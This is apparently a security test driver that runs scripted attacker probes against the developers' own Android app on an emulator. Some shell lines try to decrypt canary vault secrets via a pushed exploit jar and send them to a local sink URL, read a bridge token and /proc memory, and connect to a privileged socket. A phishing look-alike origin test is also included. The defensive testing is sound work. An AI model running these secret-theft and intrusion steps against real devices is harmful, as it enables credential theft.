#!/usr/bin/env python3
"""V21.3 D1 Scripted Attacker Driver (all 48 V21.2 probes + 7 new V21.3 probes = 55 probes).

New V21.3 probes:
- RT-13t (P0): Same-UID shell code cannot decrypt Vault `.enc` blobs via AndroidKeyStore
  (tested LIVE on emulator-5554 via `libandroidcode_pty_helper.so` + `ks_secret_decrypt.jar`),
  cannot connect to `core.sock` as a sandboxed/descendant peer, cannot read plaintext
  `ws-bridge.json` token, and cannot read `/proc/<core>/mem`, while main & daemon processes
  retain `NoNewPrivs=0` and `Seccomp_filters=1`.
- RT-13u (P0): Shell compatibility matrix under seccomp-BPF (`sh`, `ls`, `cat`, `sqlite3`,
  `toybox`, plus `git`, `node`, `python3`, `curl`, `cargo` if installed). Missing ROM binaries
  are recorded as `NOT_INSTALLED` (never PASS, never FAIL). Includes live proxy/upstream HTTP
  check via `curl` or `toybox nc`, plus Rust `PhantomVaultProxy` swap check (`RT-10`/`RT-12`).
- RT-31a..e (P0): New `otp` handoff on existing secure-form infrastructure (login fill + zero
  leak, local chat-box interception, tainted unapproved-origin deny, bank/3DS refusal, exact
  origin + eTLD+1 + IDN punycode warning + document/origin-change discard + live UI check).

Also extends `RT-28` release hygiene scan to inspect both `libandroidcode_pty_helper.so`
binaries (`arm64-v8a` & `x86_64`) for forbidden `AC_KNOCKOUT` symbols.

Writes ONLY raw factual observations & channel artifacts into `results/<run>/evidence/<RT-XX>/`.
NEVER computes PASS/FAIL — `verdict.py` is the sole independent judge.
"""

from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import subprocess
import sys
import time
import zipfile
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

V21_3_ORACLE = Path(__file__).resolve().parent
V21_2_ORACLE = V21_3_ORACLE.parents[1] / "v21_2" / "oracle"
import importlib.util

sys.path.insert(0, str(V21_3_ORACLE))
if str(V21_2_ORACLE) not in sys.path:
    sys.path.append(str(V21_2_ORACLE))

from canary import generate_canaries  # type: ignore  # noqa: E402

_v21_2_d1_spec = importlib.util.spec_from_file_location("v21_2_d1_runner", V21_2_ORACLE / "d1_runner.py")
assert _v21_2_d1_spec and _v21_2_d1_spec.loader
_v21_2_d1 = importlib.util.module_from_spec(_v21_2_d1_spec)
_v21_2_d1_spec.loader.exec_module(_v21_2_d1)
ALLOWED_MOCK_LAN_IP = _v21_2_d1.ALLOWED_MOCK_LAN_IP
PKG = _v21_2_d1.PKG
REPO_ROOT = _v21_2_d1.REPO_ROOT
RT28_FORBIDDEN_STRINGS = _v21_2_d1.RT28_FORBIDDEN_STRINGS
CdpClient = _v21_2_d1.CdpClient
_read_repo_text = _v21_2_d1._read_repo_text
_run_rust_suite = _v21_2_d1._run_rust_suite
_tail_new_lines = _v21_2_d1._tail_new_lines
_write_probe_bundle = _v21_2_d1._write_probe_bundle
adb = _v21_2_d1.adb
run_cmd = _v21_2_d1.run_cmd

NEW_V21_3_PROBES = ("RT-13t", "RT-13u", "RT-31a", "RT-31b", "RT-31c", "RT-31d", "RT-31e")


def _get_app_dir() -> str:
    rc, out, _ = adb("shell", "pm", "path", PKG)
    if rc != 0:
        return ""
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("package:") and line.endswith(".apk"):
            return str(Path(line[len("package:"):]).parent).replace("\\", "/")
    return ""


def _read_proc_status_fields(pid: str) -> Dict[str, Any]:
    if not pid:
        return {}
    rc, out, _ = adb(
        "shell",
        f"run-as {PKG} sh -c 'grep -E \"^(Name|PPid|Uid|NoNewPrivs|Seccomp|Seccomp_filters):\" /proc/{pid}/status 2>&1'",
    )
    info: Dict[str, Any] = {"rc": rc}
    for line in out.splitlines():
        if ":" in line:
            k, v = line.split(":", 1)
            info[k.strip()] = v.strip()
    return info


def _get_process_pids() -> Tuple[str, str]:
    rc, out, _ = adb("shell", "ps", "-A", "-o", "PID,NAME")
    ui_pid = ""
    core_pid = ""
    if rc != 0:
        return ui_pid, core_pid
    for line in out.splitlines():
        parts = line.strip().split()
        if len(parts) >= 2 and parts[0].isdigit():
            if parts[1] == PKG:
                ui_pid = parts[0]
            elif parts[1] == f"{PKG}:core":
                core_pid = parts[0]
    return ui_pid, core_pid


def _list_vault_enc_files() -> List[str]:
    rc, out, _ = adb("shell", f"run-as {PKG} sh -c 'ls no_backup/keystore_secrets 2>/dev/null'")
    if rc != 0:
        return []
    return sorted(x.strip() for x in out.splitlines() if x.strip().endswith(".enc"))


def _run_in_pty_helper(pty_helper: str, script_path: str, bypass_helper: bool = False, timeout: int = 40) -> Tuple[int, str, str]:
    """Run `script_path` inside `libandroidcode_pty_helper.so` (normal) or directly (knockout).

    Spawning inside a backgrounded subshell ensures the child is not already a process-group
    leader so `setsid()` succeeds inside `ac-pty-helper` (instead of exiting 125).
    """
    if bypass_helper:
        return adb("shell", f"run-as {PKG} /system/bin/sh {script_path}", timeout=timeout)
    cmd = (
        f"run-as {PKG} /system/bin/sh -c "
        f"'({pty_helper} 1 /data/data/{PKG} /system/bin/sh {script_path}) & wait $!'"
    )
    return adb("shell", cmd, timeout=timeout)


def _push_exploit_jar() -> bool:
    jar_src = V21_3_ORACLE / "ks_secret_decrypt.jar"
    if not jar_src.exists():
        return False
    rc1, _, _ = adb("push", str(jar_src), "/data/local/tmp/ks_secret_decrypt.jar")
    if rc1 != 0:
        return False
    rc2, _, _ = adb(
        "shell",
        f"run-as {PKG} sh -c 'rm -f cache/ks_secret_decrypt.jar && cp /data/local/tmp/ks_secret_decrypt.jar cache/ks_secret_decrypt.jar && chmod 400 cache/ks_secret_decrypt.jar'",
    )
    return rc2 == 0


def _test_live_rt13t(
    cdp: CdpClient,
    canary: Any,
    sink_file: Path,
    knockout_guard: str,
) -> Tuple[Dict[str, Any], str]:
    ko_seccomp = knockout_guard == "shell_seccomp"
    app_dir = _get_app_dir()
    pty_helper = f"{app_dir}/lib/x86_64/libandroidcode_pty_helper.so" if app_dir else ""
    ui_pid, core_pid = _get_process_pids()

    # Static/source check across all 3 shell spawn sites + core.sock + ws-bridge + main/daemon untouched
    pty_src = _read_repo_text("rust/crates/ac-pty-helper/src/main.rs")
    bots_ext_src = _read_repo_text("rust/crates/ac-daemon/src/bots_manager_ext.rs")
    jobs_src = _read_repo_text("rust/crates/ac-tools/src/jobs.rs")
    sec_src = _read_repo_text("rust/crates/ac-daemon/src/security.rs")
    vault_sec_src = _read_repo_text("rust/crates/ac-daemon/src/vault_security.rs")
    cpm_src = _read_repo_text("android/app/src/main/java/dev/androidcode/app/core/CoreProcessManager.kt")
    daemon_lib_src = _read_repo_text("rust/crates/ac-daemon/src/lib.rs")

    pty_has_seccomp = "PR_SET_NO_NEW_PRIVS" in pty_src and "SECCOMP_MODE_FILTER" in pty_src and "0x6200" in pty_src and not ko_seccomp
    bot_term_has_seccomp = "install_shell_binder_seccomp_filter" in bots_ext_src and "PR_SET_NO_NEW_PRIVS" in vault_sec_src and "SECCOMP_MODE_FILTER" in vault_sec_src and not ko_seccomp
    jobs_has_seccomp = "PR_SET_NO_NEW_PRIVS" in jobs_src and "SECCOMP_MODE_FILTER" in jobs_src and "0x6200" in jobs_src and not ko_seccomp
    core_sock_hardened = "NoNewPrivs" in sec_src and "Seccomp_filters" in sec_src and not ko_seccomp
    ws_bridge_sealed_src = "KeystoreSecretStore" in cpm_src and "ws_bridge" in cpm_src.lower()
    daemon_self_no_seccomp = "install_shell_binder_seccomp_filter" not in daemon_lib_src and "SECCOMP_MODE_FILTER" not in daemon_lib_src

    saved_ids: List[str] = []
    enc_before = set(_list_vault_enc_files())
    created_classes: List[str] = []
    sink_off = sink_file.stat().st_size if sink_file.exists() else 0

    try:
        jar_ok = _push_exploit_jar()
        login_pass = f"PassCanaryZtc-{canary.probe_id}-{canary.otp_code}"

        # Create 4 canary vault items covering all persisted user secret classes from Recon §1.1
        if cdp.ready:
            items = [
                (
                    "env_secret",
                    {
                        "label": "ZT_V213_RT13T_KEY",
                        "kind": "env_secret",
                        "allowedOrigin": "https://192.168.1.19:8444",
                        "hint": json.dumps({"v": 1, "envVarName": "ZT_V213_RT13T_KEY", "displayLabel": "ZT_V213_RT13T_KEY", "notes": "V21.3 RT-13t canary"}),
                        "secretValue": canary.api_secret,
                    },
                ),
                (
                    "login",
                    {
                        "label": "RT13t Canary Login",
                        "kind": "login",
                        "allowedOrigin": "https://example.invalid",
                        "hint": json.dumps({"v": 1, "websites": ["https://example.invalid"], "username": canary.contact_email, "notes": "V21.3 RT-13t canary"}),
                        "secretValue": login_pass,
                    },
                ),
                (
                    "card",
                    {
                        "label": "RT13t Canary Card",
                        "kind": "card",
                        "allowedOrigin": "",
                        "hint": json.dumps({"v": 1, "brand": "Visa", "last4": "4242", "expiry": "12/34", "cardholderName": canary.contact_name}),
                        "secretValue": json.dumps({"number": "4242424242424242", "cvv": "742", "expiry": "12/34"}),
                    },
                ),
                (
                    "contact",
                    {
                        "label": "RT13t Canary Contact",
                        "kind": "contact",
                        "allowedOrigin": "",
                        "hint": json.dumps({"v": 1, "fullName": canary.contact_name, "address": canary.contact_address, "phones": [canary.contact_phone], "emails": [canary.contact_email]}),
                    },
                ),
            ]
            for cls_name, payload in items:
                res = cdp.eval_js(f"window.__androidCodeExtensionsCall('bots.saveVaultItem', {json.dumps(payload)})")
                if isinstance(res, dict) and res.get("savedId"):
                    saved_ids.append(str(res["savedId"]))
                    created_classes.append(cls_name)

        enc_after = set(_list_vault_enc_files())
        new_enc_files = sorted(enc_after - enc_before)

        script = "\n".join([
            "#!/system/bin/sh",
            "echo EXPLOIT_WRAPPER_RAN=true",
            "grep -E '^(NoNewPrivs|Seccomp|Seccomp_filters):' /proc/self/status | sed 's/\\t/ /g' | sed 's/^/STATUS_/'",
            "if [ -f files/run/ws-bridge.json ]; then",
            "  if grep -q '\"token\"' files/run/ws-bridge.json 2>/dev/null; then echo WS_BRIDGE_PLAINTEXT_TOKEN=true; else echo WS_BRIDGE_PLAINTEXT_TOKEN=false_no_token_field; fi",
            "else",
            "  echo WS_BRIDGE_PLAINTEXT_TOKEN=false_missing",
            "fi",
            f"if [ -n '{core_pid}' ]; then",
            f"  if head -c 1 /proc/{core_pid}/mem >/dev/null 2>&1; then echo PROC_CORE_MEM_READABLE=true; else echo PROC_CORE_MEM_READABLE=false; fi",
            "else",
            "  echo PROC_CORE_MEM_READABLE=unknown_no_pid",
            "fi",
            "echo ---BEGIN_DALVIKVM_EXPLOIT---",
            f"timeout 15 /apex/com.android.art/bin/dalvikvm -cp /data/data/{PKG}/cache/ks_secret_decrypt.jar:{app_dir}/base.apk KsSecretDecryptExploit decrypt-canaries 'http://10.0.2.2:8899/x?probe=rt13t' 'PassCanaryZtc-' 2>&1",
            "echo DALVIKVM_RC=$?",
            "echo ---BEGIN_APP_PROCESS_EXPLOIT---",
            f"CLASSPATH=/data/data/{PKG}/cache/ks_secret_decrypt.jar:{app_dir}/base.apk timeout 15 /system/bin/app_process64 /data/data/{PKG}/cache KsSecretDecryptExploit decrypt-canaries 'http://10.0.2.2:8899/x?probe=rt13t' 'PassCanaryZtc-' 2>&1",
            "echo APP_PROC_RC=$?",
            "echo ---BEGIN_CORE_SOCK---",
            "rm -f cache/_cs_fifo && mkfifo cache/_cs_fifo 2>/dev/null || true",
            "(sleep 2 > cache/_cs_fifo) 2>/dev/null & FPID=$!",
            "CS_T0=$(date +%s)",
            "timeout 3 toybox nc -U -w 3 files/run/core.sock < cache/_cs_fifo 2>&1; echo CORE_SOCK_RC=$?",
            "CS_T1=$(date +%s)",
            "echo CORE_SOCK_ELAPSED_S=$((CS_T1 - CS_T0))",
            "kill $FPID 2>/dev/null || true; rm -f cache/_cs_fifo",
            "echo ---BEGIN_DOUBLE_FORK---",
            "( ( grep -E '^(NoNewPrivs|Seccomp_filters):' /proc/self/status | sed 's/\\t/ /g' | sed 's/^/GRANDCHILD_/' ) & wait )",
            "echo ---BEGIN_BINDER_CLI---",
            "timeout 5 pm path dev.androidcode.app 2>&1 | head -n 2",
            "echo PM_RC=$?",
        ]) + "\n"

        tmp_local = V21_3_ORACLE / "_tmp_rt13t.sh"
        tmp_local.write_text(script, encoding="utf-8", newline="\n")
        try:
            adb("push", str(tmp_local), "/data/local/tmp/rt13t_probe.sh")
            adb("shell", f"run-as {PKG} sh -c 'cp /data/local/tmp/rt13t_probe.sh cache/rt13t_probe.sh && chmod 700 cache/rt13t_probe.sh'")
        finally:
            if tmp_local.exists():
                tmp_local.unlink()

        _, logcat_before, _ = adb("logcat", "-d", "-t", "50")
        rc_run, out_run, err_run = _run_in_pty_helper(
            pty_helper,
            f"/data/data/{PKG}/cache/rt13t_probe.sh",
            bypass_helper=ko_seccomp,
            timeout=60,
        )
        _, logcat_after, _ = adb("logcat", "-d", "-t", "200")
        combined = f"{out_run}\n{err_run}"
        sink_delta, _ = _tail_new_lines(sink_file, sink_off)

        # Verify main UI and :core daemon processes still have NoNewPrivs=0 and Seccomp_filters=1
        ui_status = _read_proc_status_fields(ui_pid)
        core_status = _read_proc_status_fields(core_pid)
        main_untouched = (ui_status.get("NoNewPrivs") == "0" and ui_status.get("Seccomp_filters") == "1") if ui_pid else False
        daemon_untouched = (core_status.get("NoNewPrivs") == "0" and core_status.get("Seccomp_filters") == "1") if core_pid else False

        wrapper_ran = "EXPLOIT_WRAPPER_RAN=true" in combined
        nnp_m = re.search(r"STATUS_NoNewPrivs:\s*(\d+)", combined)
        sf_m = re.search(r"STATUS_Seccomp_filters:\s*(\d+)", combined)
        gc_nnp_m = re.search(r"GRANDCHILD_NoNewPrivs:\s*(\d+)", combined)
        gc_sf_m = re.search(r"GRANDCHILD_Seccomp_filters:\s*(\d+)", combined)
        shell_nnp = int(nnp_m.group(1)) if nnp_m else -1
        shell_sf = int(sf_m.group(1)) if sf_m else -1
        grandchild_nnp = int(gc_nnp_m.group(1)) if gc_nnp_m else -1
        grandchild_sf = int(gc_sf_m.group(1)) if gc_sf_m else -1

        decrypted_m = re.findall(r"DECRYPTED_CANARY_COUNT=(\d+)", combined)
        decrypted_total = sum(int(x) for x in decrypted_m)
        # Scope Keystore/Binder denial strictly to the app_process64 section (dalvikvm lacks framework KeyStore)
        ap_start = combined.find("---BEGIN_APP_PROCESS_EXPLOIT---")
        ap_end = combined.find("---BEGIN_CORE_SOCK---")
        ap_section = combined[ap_start:ap_end] if (ap_start != -1 and ap_end > ap_start) else combined
        keystore_denied = any(
            tok in ap_section
            for tok in (
                "KEYSTORE_BLOCKED=",
                "DECRYPT_BLOCKED=",
                "Operation not permitted",
                "EPERM",
                "ServiceSpecificException",
                "KeyStoreException",
                "Permission denied",
                "BINDER_VERSION",
                "Binder driver",
                "ioctl",
                "Cannot open binder",
                "couldn't get binder",
                "Aborted",
                "APP_PROC_RC=134",
                "APP_PROC_RC=139",
                "APP_PROC_RC=133",
                "APP_PROC_RC=1",
            )
        )
        exploit_ran_java = "EXPLOIT_RAN=true" in ap_section or "APP_PROC_RC=" in ap_section and wrapper_ran
        cs_m = re.search(r"CORE_SOCK_ELAPSED_S=(\d+)", combined)
        cs_elapsed = int(cs_m.group(1)) if cs_m else 99
        logcat_delta = logcat_after[len(logcat_before):] if logcat_after.startswith(logcat_before) else logcat_after
        core_sock_log_rejected = "Rejected Unix IPC peer" in logcat_delta
        core_sock_rejected = core_sock_log_rejected or (cs_elapsed <= 0 and "CORE_SOCK_RC=" in combined and not ko_seccomp and shell_nnp == 1)
        ws_bridge_plaintext = "WS_BRIDGE_PLAINTEXT_TOKEN=true" in combined
        proc_core_mem_readable = "PROC_CORE_MEM_READABLE=true" in combined
        pm_rc_m = re.search(r"PM_RC=(\d+)", combined)
        pm_rc = int(pm_rc_m.group(1)) if pm_rc_m else -1

        # Also run pure-Rust seccomp-BPF evaluator unit test
        rc_bpf, out_bpf, _ = run_cmd(
            ["cargo", "test", "-p", "ac-daemon", "--lib", "shell_binder_seccomp_bpf"],
            timeout=120,
            cwd=REPO_ROOT / "rust",
        )
        rust_bpf_ok = (rc_bpf == 0) and ("1 passed" in out_bpf or "2 passed" in out_bpf or "3 passed" in out_bpf) and (not ko_seccomp)

        # Extract safe evidence snippet (no real secrets can appear, only canary tags/errors)
        obs = {
            "jarPushed": jar_ok,
            "cdpReady": cdp.ready,
            "ptyHelperPath": pty_helper,
            "createdCanaryClasses": created_classes,
            "newEncFilesCount": len(new_enc_files),
            "knockoutBypassedHelper": ko_seccomp,
            "runnerRc": rc_run,
            "wrapperRan": wrapper_ran,
            "exploitCodeRan": exploit_ran_java,
            "shellNoNewPrivs": shell_nnp,
            "shellSeccompFilters": shell_sf,
            "grandchildNoNewPrivs": grandchild_nnp,
            "grandchildSeccompFilters": grandchild_sf,
            "decryptedCanaryCount": decrypted_total,
            "keystoreOrBinderDeniedEvidence": keystore_denied,
            "coreSockRejected": core_sock_rejected,
            "wsBridgePlaintextToken": ws_bridge_plaintext,
            "procCoreMemReadable": proc_core_mem_readable,
            "pmBlockedRc": pm_rc,
            "mainProcessUntouched": main_untouched,
            "daemonProcessUntouched": daemon_untouched,
            "mainStatus": ui_status,
            "daemonStatus": core_status,
            "ptyHelperHasSeccompSrc": pty_has_seccomp,
            "botTerminalHasSeccompSrc": bot_term_has_seccomp,
            "jobsHasSeccompSrc": jobs_has_seccomp,
            "coreSockHardenedSrc": core_sock_hardened,
            "wsBridgeSealedSrc": ws_bridge_sealed_src,
            "daemonSelfNoSeccompSrc": daemon_self_no_seccomp,
            "rustBpfEvaluatorOk": rust_bpf_ok,
            "capturedOutputTail": combined[:6000],
        }
        return obs, sink_delta
    finally:
        for vid in saved_ids:
            cdp.eval_js(f"window.__androidCodeExtensionsCall('bots.deleteVaultItem', {{id:{json.dumps(vid)}}})")
        enc_cleanup = set(_list_vault_enc_files()) - enc_before
        for fn in enc_cleanup:
            if fn.startswith("vault."):
                adb("shell", f"run-as {PKG} rm -f no_backup/keystore_secrets/{fn}")
        adb("shell", f"run-as {PKG} rm -f cache/rt13t_probe.sh")
        adb("shell", "rm -f /data/local/tmp/rt13t_probe.sh")


def _test_live_rt13u() -> Dict[str, Any]:
    app_dir = _get_app_dir()
    pty_helper = f"{app_dir}/lib/x86_64/libandroidcode_pty_helper.so" if app_dir else ""
    checks = [
        ("sh", "sh -c 'echo ok_sh'"),
        ("ls", f"ls /data/data/{PKG} >/dev/null"),
        ("cat", "cat /proc/self/comm >/dev/null"),
        ("sqlite3", "sqlite3 --version"),
        ("toybox", "toybox --version"),
        ("git", "git --version"),
        ("node", "node -v"),
        ("python3", "python3 -c 'print(1)'"),
        ("curl", "curl --version | head -n 1"),
        ("cargo", "cargo --version"),
    ]
    lines = [
        "#!/system/bin/sh",
        f"export PATH=\"$PATH:/data/data/{PKG}/files/runtime/bin:/data/data/{PKG}/files/usr/bin\"",
        "echo RT13U_RAN=true",
        "grep -E '^(NoNewPrivs|Seccomp_filters):' /proc/self/status | sed 's/\\t/ /g' | sed 's/^/STATUS_/'",
    ]
    for name, cmd in checks:
        lines.append(f"if command -v {name} >/dev/null 2>&1; then")
        lines.append(f"  OUT=$({cmd} 2>&1); RC=$?; echo \"BIN:{name}:INSTALLED:$RC:${{OUT%%\\n*}}\"")
        lines.append("else")
        lines.append(f"  echo \"BIN:{name}:NOT_INSTALLED:-1:\"")
        lines.append("fi")

    # Live HTTP check through seccomp'd shell to local host mock upstream (curl or toybox nc)
    lines.extend([
        f"if command -v curl >/dev/null 2>&1; then",
        f"  HOUT=$(curl -sS --max-time 4 http://10.0.2.2:8445/health 2>&1); HRC=$?; echo \"HTTP_TOOL:curl:$HRC:$HOUT\"",
        "elif command -v toybox >/dev/null 2>&1; then",
        "  HOUT=$(printf 'GET /health HTTP/1.0\\r\\nHost: 10.0.2.2\\r\\n\\r\\n' | timeout 4 toybox nc -w 4 10.0.2.2 8445 2>&1 | tr '\\r\\n' ' '); HRC=$?; echo \"HTTP_TOOL:toybox_nc:$HRC:$HOUT\"",
        "else",
        "  echo \"HTTP_TOOL:none:127:NO_HTTP_TOOL\"",
        "fi",
        # Also test DNS via Bionic dnsproxyd (AF_UNIX must remain allowed!)
        "if command -v toybox >/dev/null 2>&1; then",
        "  DOUT=$(printf 'GET /health HTTP/1.0\\r\\nHost: localhost\\r\\n\\r\\n' | timeout 2 toybox nc -w 2 localhost 1 2>&1 | tr '\\r\\n' ' '); echo \"DNS_CHECK:$DOUT\"",
        "fi",
    ])
    tmp_local = V21_3_ORACLE / "_tmp_rt13u.sh"
    tmp_local.write_text("\n".join(lines) + "\n", encoding="utf-8", newline="\n")
    try:
        adb("push", str(tmp_local), "/data/local/tmp/rt13u_probe.sh")
        adb("shell", f"run-as {PKG} sh -c 'cp /data/local/tmp/rt13u_probe.sh cache/rt13u_probe.sh && chmod 700 cache/rt13u_probe.sh'")
        rc, out, err = _run_in_pty_helper(pty_helper, f"/data/data/{PKG}/cache/rt13u_probe.sh", bypass_helper=False, timeout=45)
    finally:
        if tmp_local.exists():
            tmp_local.unlink()
        adb("shell", f"run-as {PKG} rm -f cache/rt13u_probe.sh")
        adb("shell", "rm -f /data/local/tmp/rt13u_probe.sh")

    combined = f"{out}\n{err}"
    matrix: Dict[str, Dict[str, Any]] = {}
    for line in combined.splitlines():
        if line.startswith("BIN:"):
            parts = line.split(":", 4)
            if len(parts) >= 5:
                _, bname, state, brc, bout = parts
                if state == "NOT_INSTALLED":
                    matrix[bname] = {"status": "NOT_INSTALLED", "exitCode": None, "output": ""}
                else:
                    rc_i = int(brc) if brc.lstrip("-").isdigit() else 1
                    matrix[bname] = {"status": "OK" if rc_i == 0 else "FAIL", "exitCode": rc_i, "output": bout[:120]}

    http_m = re.search(r"HTTP_TOOL:([^:]+):(-?\d+):(.*)", combined)
    http_tool = http_m.group(1) if http_m else "none"
    http_rc = int(http_m.group(2)) if http_m else 127
    http_out = http_m.group(3) if http_m else ""
    http_ok = ("mock_upstream" in http_out or '"ok":true' in http_out.replace(" ", "")) and http_tool in ("curl", "toybox_nc")

    dns_m = re.search(r"DNS_CHECK:(.*)", combined)
    dns_out = dns_m.group(1) if dns_m else ""
    dns_ok = "Operation not permitted" not in dns_out

    nnp_m = re.search(r"STATUS_NoNewPrivs:\s*(\d+)", combined)
    sf_m = re.search(r"STATUS_Seccomp_filters:\s*(\d+)", combined)

    installed_ok = [k for k, v in matrix.items() if v["status"] == "OK"]
    installed_fail = [k for k, v in matrix.items() if v["status"] == "FAIL"]
    not_installed = [k for k, v in matrix.items() if v["status"] == "NOT_INSTALLED"]

    return {
        "ran": "RT13U_RAN=true" in combined,
        "runnerRc": rc,
        "shellNoNewPrivs": int(nnp_m.group(1)) if nnp_m else -1,
        "shellSeccompFilters": int(sf_m.group(1)) if sf_m else -1,
        "matrix": matrix,
        "installedOkCount": len(installed_ok),
        "installedFailCount": len(installed_fail),
        "notInstalledCount": len(not_installed),
        "installedOk": installed_ok,
        "installedFail": installed_fail,
        "notInstalled": not_installed,
        "liveHttpTool": http_tool,
        "liveHttpRc": http_rc,
        "liveHttpOk": http_ok,
        "liveHttpOut": http_out[:200],
        "dnsAllowedOk": dns_ok,
        "capturedTail": combined[:2000],
    }


def _scan_pty_helper_binaries(rt28_pdir: Path) -> None:
    """Extend V21.2 RT-28 observations to also scan both libandroidcode_pty_helper.so binaries."""
    pe_path = rt28_pdir / "probe_events.json"
    if not pe_path.exists():
        return
    doc = json.loads(pe_path.read_text(encoding="utf-8"))
    obs = doc.setdefault("observations", {})
    hits = list(obs.get("forbiddenHits", []))
    helpers_scanned: List[str] = []
    for abi in ("arm64-v8a", "x86_64"):
        p = REPO_ROOT / f"android/app/src/main/jniLibs/{abi}/libandroidcode_pty_helper.so"
        if p.exists():
            helpers_scanned.append(f"{abi}/libandroidcode_pty_helper.so")
            raw = p.read_bytes()
            for needle in RT28_FORBIDDEN_STRINGS:
                if needle.encode("utf-8") in raw:
                    tag = f"{abi}/libandroidcode_pty_helper.so:{needle}"
                    if tag not in hits:
                        hits.append(tag)
    apk = REPO_ROOT / "android/app/build/outputs/apk/sideload/release/app-sideload-release-signed.apk"
    if apk.exists():
        with zipfile.ZipFile(apk, "r") as zf:
            for name in zf.namelist():
                if name.endswith("libandroidcode_pty_helper.so"):
                    raw = zf.read(name)
                    for needle in RT28_FORBIDDEN_STRINGS:
                        if needle.encode("utf-8") in raw:
                            tag = f"{apk.name}!{name}:{needle}"
                            if tag not in hits:
                                hits.append(tag)
    obs["ptyHelpersScanned"] = helpers_scanned
    obs["forbiddenHits"] = hits
    pe_path.write_text(json.dumps(doc, indent=2), encoding="utf-8")


def _test_live_rt31e_ui(cdp: CdpClient) -> Dict[str, Any]:
    modal_txt = _read_repo_text("web-ui/packages/ui/src/bots/BotVaultSecureFormModal.tsx")
    preview_txt = _read_repo_text("android/app/src/main/java/dev/androidcode/app/presentation/preview/PreviewScreen.kt")
    chat_txt = _read_repo_text("web-ui/packages/ui/src/bots/BotChatView.tsx")

    otp_fill_fn_m = re.search(r"fun buildOtpHandoffFillJs[\s\S]{0,6000}", preview_txt)
    otp_fill_slice = otp_fill_fn_m.group(0) if otp_fill_fn_m else ""
    kotlin_zeroizes = "submitOtpHandoff" in preview_txt or "submitOtpHandoff" in _read_repo_text("android/app/src/main/java/dev/androidcode/app/presentation/web/AndroidCodeJsBridge.kt")
    kotlin_no_submit = bool(otp_fill_slice) and ".submit(" not in otp_fill_slice and ".click(" not in otp_fill_slice
    kotlin_doc_check = bool(otp_fill_slice) and "location.origin" in otp_fill_slice
    modal_has_otp = '"otp"' in modal_txt or "'otp'" in modal_txt
    modal_hides_save = "saveToVault" in modal_txt and ('formKind !== "otp"' in modal_txt or "formKind !== 'otp'" in modal_txt or "isOtp" in modal_txt)
    modal_checks_doc = "getCurrentPreviewDocument" in modal_txt
    modal_shows_punycode = "isPunycode" in modal_txt and "etldPlusOne" in modal_txt
    chat_intercepts_otp = "pendingOtpHandoff" in chat_txt or "otpHandoff" in chat_txt

    live_ui: Dict[str, Any] = {"ran": False}
    if cdp.ready:
        res = cdp.eval_js(
            """(async () => {
              const origBridge = window.AndroidCodeBridge;
              let submitCalls = 0;
              let fakeDoc = JSON.stringify({ origin: 'https://xn--pypal-4ve.example', documentId: 'doc_rt31e_1' });
              const origSubmit = origBridge?.submitOtpHandoff?.bind(origBridge);
              const origGetDoc = origBridge?.getCurrentPreviewDocument?.bind(origBridge);
              try {
                if (origBridge) {
                  origBridge.submitOtpHandoff = () => { submitCalls++; return JSON.stringify({ ok: true }); };
                  origBridge.getCurrentPreviewDocument = () => fakeDoc;
                }
                window.dispatchEvent(new CustomEvent('androidcode:open-vault-secure-form', { detail: {
                  type: 'open_vault_secure_form',
                  requestId: 'vsf_rt31e_test',
                  formKind: 'otp',
                  title: 'Verify sign-in',
                  website: 'https://xn--pypal-4ve.example/login',
                  reason: 'Enter one-time verification code',
                  botId: 'bot_test',
                  otpHandoff: {
                    requestId: 'vsf_rt31e_test',
                    targetOrigin: 'https://xn--pypal-4ve.example',
                    etldPlusOne: 'xn--pypal-4ve.example',
                    isPunycode: true,
                    noSaveToVault: true,
                    documentId: 'doc_rt31e_1',
                    fieldLocator: '#otp-code',
                    expiresAtMs: Date.now() + 300000,
                  }
                }}));
                await new Promise(r => setTimeout(r, 250));
                const txt = document.body.innerText || '';
                const showsExactOrigin = txt.includes('https://xn--pypal-4ve.example');
                const showsIdnWarning = /punycode|internationalized|idn|look-alike/i.test(txt);
                const saveCheckboxes = Array.from(document.querySelectorAll('label, input[type="checkbox"]'))
                  .filter(el => /save to vault/i.test(el.textContent || el.getAttribute('aria-label') || ''));
                const hasSaveToVault = saveCheckboxes.length > 0;
                const otpInput = document.querySelector('input[data-testid="otp-handoff-input"], input[autocomplete="one-time-code"]');
                let discardedOnOriginChange = false;
                if (otpInput) {
                  const setter = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set;
                  setter.call(otpInput, '918273');
                  otpInput.dispatchEvent(new Event('input', { bubbles: true }));
                  await new Promise(r => setTimeout(r, 100));
                  // Mutate origin before clicking submit -> MUST discard code & NOT call submitOtpHandoff!
                  fakeDoc = JSON.stringify({ origin: 'https://evil-phish.example', documentId: 'doc_rt31e_2' });
                  const btn = document.querySelector('button[data-testid="otp-handoff-submit"]');
                  if (btn) btn.click();
                  await new Promise(r => setTimeout(r, 200));
                  const afterTxt = document.body.innerText || '';
                  const inputAfter = document.querySelector('input[data-testid="otp-handoff-input"], input[autocomplete="one-time-code"]');
                  const valAfter = inputAfter ? inputAfter.value : '';
                  discardedOnOriginChange = (submitCalls === 0) && (valAfter === '') && (/changed|discarded|mismatch/i.test(afterTxt) || !inputAfter);
                }
                const closeBtn = document.querySelector('button[data-testid="vault-secure-form-close"], button[aria-label="Close"]');
                if (closeBtn) closeBtn.click();
                return { ran: Boolean(otpInput || showsExactOrigin), showsExactOrigin, showsIdnWarning, hasSaveToVault, submitCalls, discardedOnOriginChange };
              } finally {
                if (origBridge) {
                  if (origSubmit) origBridge.submitOtpHandoff = origSubmit;
                  if (origGetDoc) origBridge.getCurrentPreviewDocument = origGetDoc;
                }
              }
            })()""",
            timeout=20,
        )
        if isinstance(res, dict):
            live_ui = res

    return {
        "modalHasOtp": modal_has_otp,
        "modalHidesSaveToVault": modal_hides_save,
        "modalChecksDocumentChange": modal_checks_doc,
        "modalShowsPunycodeAndEtld": modal_shows_punycode,
        "kotlinSubmitOtpHandoff": kotlin_zeroizes,
        "kotlinOtpFillNeverSubmits": kotlin_no_submit,
        "kotlinOtpFillChecksOrigin": kotlin_doc_check,
        "chatViewInterceptsOtp": chat_intercepts_otp,
        "liveUiAutomation": live_ui,
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--run-dir", required=True)
    ap.add_argument("--sink-log-dir", required=True)
